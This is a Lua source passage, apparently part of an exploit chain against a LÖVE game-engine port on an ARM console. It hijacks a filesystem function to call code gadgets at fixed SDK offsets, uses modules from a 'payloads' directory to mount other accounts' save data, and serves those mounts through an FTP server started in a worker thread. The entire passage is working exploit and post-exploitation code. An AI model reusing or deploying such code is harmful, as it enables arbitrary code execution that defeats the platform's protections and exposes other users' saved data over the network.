-- IPC breadcrumbs: every savefs phase lands in the worker status channel,
-- so a hang names the exact call it died in.
rawset(_G,"__SAVEFS_LOG",function(phase) log("fsio "..phase) end)
log("phase:fs-chain-loaded")

local victim=love.filesystem.getInfo
local call=ffi_call.gp_invoke
-- Bridge sanity: the ARM generic timer, read twice through this VM's own
-- bridge, must return nonzero strictly increasing values (byte-gated).
local TICK_OFF,TICK_HEX=1274432,"20e03bd5c0035fd6"
-- Real 10ms sleeps: the SDK SleepThread wrapper (byte-gated), so this
-- worker does not busy-spin between steps (love.timer is unavailable in
-- worker states on this port).
local SLEEP_OFF,SLEEP_HEX=1274112,"b0cf1214"
do
    local function hexat(off,n)
        local p=ffi.cast("const uint8_t*",ffi.cast("uintptr_t",SDK+off))
        local t={}
        for i=0,n-1 do t[#t+1]=("%02x"):format(tonumber(p[i])) end
        return table.concat(t)
    end
    assert(hexat(TICK_OFF,8)==TICK_HEX,"tick gadget mismatch")
    assert(hexat(SLEEP_OFF,4)==SLEEP_HEX,"sleep gadget mismatch")
end
local t1=call(ffi,victim,info,SDK+TICK_OFF,{})
local t2=call(ffi,victim,info,SDK+TICK_OFF,{})
if not (t1 and t2) then fatal("tick dispatch failed") return end
local v1,v2=tonumber(t1.raw),tonumber(t2.raw)
if not (v1 and v2 and v1>0 and v2>v1) then
    fatal(("tick not monotonic: %s %s"):format(tostring(v1),tostring(v2)))
    return
end
log(("bridge ok: tick %d < %d"):format(v1,v2))

-- Account-save mounts: cmd51 clones for every configured non-current
-- uid. TargetLocked means the SDK already has that save mounted, i.e. it
-- IS the current user - the FTP root already shows it.
local mounts={}
for _,uid in ipairs(MOUNT_UIDS) do
    local backend,why=savefs.open(uid)
    if backend then
        mounts[#mounts+1]={prefix="save/account/"..uid,fs=backend}
        log("mount save/account/"..uid)
    elseif why=="mounted" then
        log("skip "..uid.." (current user: the root view)")
    else
        log("skip "..uid.." ("..tostring(why)..")")
    end
end

-- Startup self-test: the exact query that hung in earlier FTP-worker
-- runs, executed BEFORE the FTP server exists. Breadcrumbs via savefs's
-- __SAVEFS_LOG (already wired) land in the status channel.
if mounts[1] then
    log("selftest: type .lovegame on mount 1")
    local ok,etype=pcall(function() return mounts[1].fs.getEntryType(".lovegame") end)
    log("selftest: ok="..tostring(ok).." etype="..tostring(etype))
    if not ok or etype==nil then
        -- fail CLEAN: never leak the mount handles like the earlier
        -- assert-death did
        for i,mount in ipairs(mounts) do
            pcall(function() mount.fs.close() end)
        end
        fatal("selftest failed; mounts closed; see fsio breadcrumbs")
        return
    end
end

-- Socket adapter: the process-global nifm/bsd:u state was initialized on
-- the main thread; raw socket operations run here (thread affinity is
-- hardware-proven for bind/listen/accept/recv/send).
local adapter=socket.new(ffi,victim,info,call)
adapter.initialized=true
local ok_ip,why_ip=adapter:refresh_ip()
if not ok_ip or not adapter.ip then fatal("no IP: "..tostring(why_ip)) return end
log("ip "..tostring(adapter.ip))
local control,why=adapter:listener(CONTROL_PORT,4)
if not control then fatal("control listener: "..tostring(why)) return end
local pasv,why2=adapter:listener(PASV_PORT,4)
if not pasv then
    adapter:close(control)
    fatal("pasv listener: "..tostring(why2)) return
end
log(("listeners control=%d pasv=%d (worker-thread bind)"):format(control,pasv))

local io=adapter:transport()
local clock=os.clock
local server=ftp_server.new(io,love.filesystem,control,pasv,
    adapter.ip,PASV_PORT,clock,
    function(kind,detail) log("ftp "..tostring(kind).." "..tostring(detail)) end,
    {mounts=mounts})
log("READY worker ftp on control "..CONTROL_PORT.." (PASV "..PASV_PORT..", "
    ..#mounts.." account mounts)")
local steps=0
while true do
    if ctl:peek()=="stop" then ctl:pop() break end
    server:step()
    steps=steps+1
    if steps%200==0 then
        local r1=call(ffi,victim,info,SDK+SLEEP_OFF,{10*1000*1000})
        if not r1 then fatal("sleep dispatch failed") return end
    end
end
server:close_all("worker stop")
for _,mount in ipairs(mounts) do
    local ok3,err3=pcall(function() return mount.fs.close() end)
    log("unmount "..mount.prefix.." "..tostring(ok3 and "ok" or err3))
end
pcall(function() io.close(control) end)
pcall(function() io.close(pasv) end)
log("STOPPED")
]==]

local ctl=love.thread.getChannel("blftpx_ctl")
local status=love.thread.getChannel("blftpx_status")
while ctl:peek() do ctl:pop() end
while status:peek() do status:pop() end
for _,name in ipairs({"bl/jffi.lua","bl/ffi_call.lua",
                      "bl/socket_types.lua","bl/socket.lua"}) do
    ctl:push("module") ctl:push(name) ctl:push(MODS[name])
end
ctl:push("module") ctl:push("bl/ftp.lua") ctl:push(FTP_SRC)
ctl:push("module") ctl:push("bl/ftp_server.lua") ctl:push(FTP_SERVER_SRC)
ctl:push("module") ctl:push("payloads/fs/ipc_packet.lua") ctl:push(FS_SRC[0])
ctl:push("module") ctl:push("payloads/fs/path_packet.lua") ctl:push(FS_SRC[1])
ctl:push("module") ctl:push("payloads/fs/domain_packet.lua") ctl:push(FS_SRC[2])
ctl:push("module") ctl:push("payloads/fs/service_prepare.lua") ctl:push(FS_SRC[3])
ctl:push("module") ctl:push("payloads/fs/service_open.lua") ctl:push(FS_SRC[4])
ctl:push("module") ctl:push("payloads/fs/service_init.lua") ctl:push(FS_SRC[5])
ctl:push("module") ctl:push("payloads/fs/svc.lua") ctl:push(FS_SRC[6])
ctl:push("module") ctl:push("payloads/fs/race/lib/savefs.lua") ctl:push(FS_SRC[7])
ctl:push("sdk_base") ctl:push(BL.info.sdk_base)
local parts={}
for k,v in pairs(BL.info.off) do
    assert(type(v)=="number","non-numeric offset: "..tostring(k))
    parts[#parts+1]=("[%q]=%d"):format(k,v)
end
ctl:push("off") ctl:push("return {"..table.concat(parts,",").."}")
ctl:push("control_port") ctl:push(CONTROL_PORT)
ctl:push("pasv_port") ctl:push(PASV_PORT)
ctl:push("mount_uids") ctl:push(#MOUNT_UIDS)
for _,uid in ipairs(MOUNT_UIDS) do ctl:push(uid) end
ctl:push("go")

local thread
local filedata=love.filesystem.newFileData(WORKER,"ftp_thread_worker.lua")
local ok,t=pcall(love.thread.newThread,filedata)
if not (ok and t) then ok,t=pcall(love.thread.newThread,WORKER) end
assert(ok and t,"newThread failed: "..tostring(t))
local exp={thread=t,ctl=ctl,status=status,
           thread_errors=require("bl.hooks").thread_errors or 0,terminal=false}
function exp.report()
    local lines={}
    while true do
        local ok2,m=pcall(function() return status:peek() end)
        if not ok2 or m==nil then break end
        status:pop()
        lines[#lines+1]=tostring(m)
        if tostring(m):find("STOPPED",1,true)
           or tostring(m):find("FATAL",1,true) then
            exp.terminal=true
        end
    end
    if #lines==0 then return "(no worker messages yet)" end
    return table.concat(lines,"\n")
end
function exp.stop() ctl:push("stop") return "stop requested; poll report()" end
_G.__BL_FTP_THREAD=exp
t:start()
-- Every worker status line is mirrored into bl_log as it arrives, so a
-- hard crash still leaves the last completed phase readable after reboot.
local deadline=love.timer.getTime()+5
local lines={}
while love.timer.getTime()<deadline do
    local done=false
    while true do
        local ok2,m=pcall(function() return status:peek() end)
        if not ok2 or m==nil then break end
        status:pop()
        m=tostring(m)
        lines[#lines+1]=m
        log.log("[FTPX] "..m)
        if m:find("READY",1,true) or m:find("FATAL",1,true) then done=true end
        if m:find("FATAL",1,true) or m:find("STOPPED",1,true) then
            exp.terminal=true
        end
    end
    if done then break end
    love.timer.sleep(0.05)
end
local last=(#lines>0) and table.concat(lines,"\n") or "(no worker messages)"
return ("FTP THREAD EXPERIMENT control=%d pasv=%d\n%s")
    :format(CONTROL_PORT,PASV_PORT,last)
